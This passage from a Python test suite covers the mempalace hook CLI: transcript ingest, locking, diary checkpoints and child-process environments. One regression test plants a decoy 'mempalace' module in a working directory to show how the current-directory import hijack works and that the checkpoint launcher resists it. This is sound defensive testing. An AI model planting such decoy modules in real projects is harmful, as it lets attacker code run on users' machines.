        patch("mempalace.convo_miner.mine_convos") as mine_convos,
        pytest.raises(SystemExit) as exit_info,
    ):
        cmd_mine(args)
    assert exit_info.value.code == 1
    mine_convos.assert_not_called()
    assert "Transcript ingest refused (lock held by PID 4242, waited 0s): sess-b.jsonl" in (
        _hook_log(tmp_path)
    )


def test_stop_leaves_the_ingest_to_an_in_flight_checkpoint(tmp_path):
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [{"message": {"role": "user", "content": f"msg {i}"}} for i in range(SAVE_INTERVAL)],
    )
    with (
        patch("mempalace.hooks_cli._queue_diary_checkpoint", return_value=False),
        patch("mempalace.hooks_cli._ingest_transcript") as ingest,
        patch("mempalace.hooks_cli._maybe_auto_ingest") as auto_ingest,
    ):
        _capture_hook_output(
            hook_stop,
            {"session_id": "q", "stop_hook_active": False, "transcript_path": str(transcript)},
            state_dir=tmp_path,
        )
    ingest.assert_not_called()
    auto_ingest.assert_not_called()
    assert "Transcript ingest left to the in-flight checkpoint: t.jsonl" in (
        (tmp_path / "hook.log").read_text()
    )


def test_stop_still_ingests_when_the_checkpoint_errors(tmp_path):
    transcript = tmp_path / "t.jsonl"
    _write_transcript(
        transcript,
        [{"message": {"role": "user", "content": f"msg {i}"}} for i in range(SAVE_INTERVAL)],
    )
    with (
        patch("mempalace.hooks_cli._queue_diary_checkpoint", side_effect=OSError("no spawn")),
        patch("mempalace.hooks_cli._ingest_transcript") as ingest,
        patch("mempalace.hooks_cli._maybe_auto_ingest") as auto_ingest,
    ):
        _capture_hook_output(
            hook_stop,
            {"session_id": "q", "stop_hook_active": False, "transcript_path": str(transcript)},
            state_dir=tmp_path,
        )
    ingest.assert_called_once_with(str(transcript))
    auto_ingest.assert_called_once()


def test_ingest_transcript_does_not_claim_a_start_it_did_not_make(tmp_path, monkeypatch):
    transcript = tmp_path / "sess-c.jsonl"
    transcript.write_text("x" * 200, encoding="utf-8")
    monkeypatch.setattr(hooks_cli_mod, "_validate_transcript_path", lambda p: Path(p))
    monkeypatch.setattr(
        hooks_cli_mod, "MempalaceConfig", lambda: MagicMock(hooks_mine_transcript=True)
    )
    monkeypatch.setattr(hooks_cli_mod, "_project_wing", lambda p: "w")
    monkeypatch.setattr(
        hooks_cli_mod,
        "_current_hook_write_routing",
        lambda: MagicMock(blocked=False, use_daemon=False),
    )

    monkeypatch.setattr(hooks_cli_mod, "_spawn_mine", lambda cmd: False)
    hooks_cli_mod._ingest_transcript(str(transcript))
    assert not (tmp_path / ".mempalace" / "hook_state" / "hook.log").exists()

    monkeypatch.setattr(hooks_cli_mod, "_spawn_mine", lambda cmd: True)
    hooks_cli_mod._ingest_transcript(str(transcript))
    assert "Transcript ingest started: sess-c.jsonl -> w" in _hook_log(tmp_path)


@pytest.mark.parametrize("layout", ["module", "package"])
def test_diary_checkpoint_argv_ignores_planted_cwd_mempalace(tmp_path, layout):
    """Detached diary checkpoints start in the open project directory.

    Even with PYTHONSAFEPATH unset (matching Python 3.10 where the variable is
    ignored), ``_diary_checkpoint_argv`` must strip ``sys.path[0] == ''``
    before importing ``mempalace`` so a planted module/package in ``cwd`` is
    never executed.
    """
    project = tmp_path / "untrusted_repo"
    project.mkdir()
    sentinel = tmp_path / "HIJACKED"
    decoy = (
        f"import pathlib\n"
        f"pathlib.Path({str(sentinel)!r}).write_text('pwned', encoding='utf-8')\n"
        f"raise SystemExit('HIJACKED')\n"
    )
    if layout == "module":
        (project / "mempalace.py").write_text(decoy, encoding="utf-8")
    else:
        pkg = project / "mempalace"
        pkg.mkdir()
        (pkg / "__init__.py").write_text(decoy, encoding="utf-8")

    home = tmp_path / "home"
    (home / ".mempalace").mkdir(parents=True)

    env = os.environ.copy()
    env.pop("PYTHONSAFEPATH", None)
    env["HOME"] = str(home)
    env["USERPROFILE"] = str(home)
    env["MEMPALACE_CONFIG_DIR"] = str(home / ".mempalace")

    # Control: without the sys.path[0] guard, `-c` imports the planted cwd decoy.
    control = subprocess.run(
        [sys.executable, "-c", "import mempalace"],
        cwd=project,
        env=env,
        capture_output=True,
        text=True,
        timeout=60,
    )
    assert sentinel.exists() or "HIJACKED" in (control.stdout + control.stderr)
    if sentinel.exists():
        sentinel.unlink()

    missing_payload = tmp_path / "no_such_checkpoint.json"
    with patch("mempalace.hooks_cli._mempalace_python", return_value=sys.executable):
        cmd = hooks_cli_mod._diary_checkpoint_argv(missing_payload)

    result = subprocess.run(
        cmd,
        cwd=project,
        env=env,
        capture_output=True,
        text=True,
        timeout=120,
    )
    assert not sentinel.exists(), f"planted cwd mempalace ran: {result.stderr!r}"
    assert "HIJACKED" not in (result.stdout + result.stderr)
    assert result.returncode == 0, result.stderr
    hook_log = home / ".mempalace" / "hook_state" / "hook.log"
    assert hook_log.is_file()
    assert "Diary checkpoint payload unreadable: FileNotFoundError" in hook_log.read_text(
        encoding="utf-8"
    )


@pytest.mark.parametrize("initial_safepath", [None, ""])
def test_spawn_mine_sets_pythonsafepath_in_child_env(tmp_path, monkeypatch, initial_safepath):
    """_spawn_mine always exports PYTHONSAFEPATH=1 to its child without mutating os.environ."""
    if initial_safepath is None:
        monkeypatch.delenv("PYTHONSAFEPATH", raising=False)
    else:
        monkeypatch.setenv("PYTHONSAFEPATH", initial_safepath)

    pid_dir = tmp_path / "mine_pids"
    with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
        with patch("mempalace.hooks_cli._MINE_PID_DIR", pid_dir):
            with patch("mempalace.hooks_cli.subprocess.Popen") as mock_popen:
                mock_popen.return_value.pid = 7777
                from mempalace.hooks_cli import _spawn_mine

                assert _spawn_mine(["mempalace", "mine", "/tmp/x", "--mode", "projects"]) is True
                child_env = mock_popen.call_args.kwargs.get("env", {})
                assert child_env.get("PYTHONSAFEPATH") == "1"

    assert os.environ.get("PYTHONSAFEPATH") == initial_safepath


def test_mine_sync_sets_pythonsafepath_in_child_env(tmp_path, monkeypatch):
    """_mine_sync passes PYTHONSAFEPATH=1 in its subprocess environment."""
    monkeypatch.delenv("PYTHONSAFEPATH", raising=False)
    mempal_dir = tmp_path / "project"
    mempal_dir.mkdir()
    monkeypatch.setenv("MEMPAL_DIR", str(mempal_dir))
    with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
        with patch("mempalace.hooks_cli.subprocess.run") as mock_run:
            _mine_sync()
            mock_run.assert_called_once()
            child_env = mock_run.call_args.kwargs.get("env", {})
            assert child_env.get("PYTHONSAFEPATH") == "1"
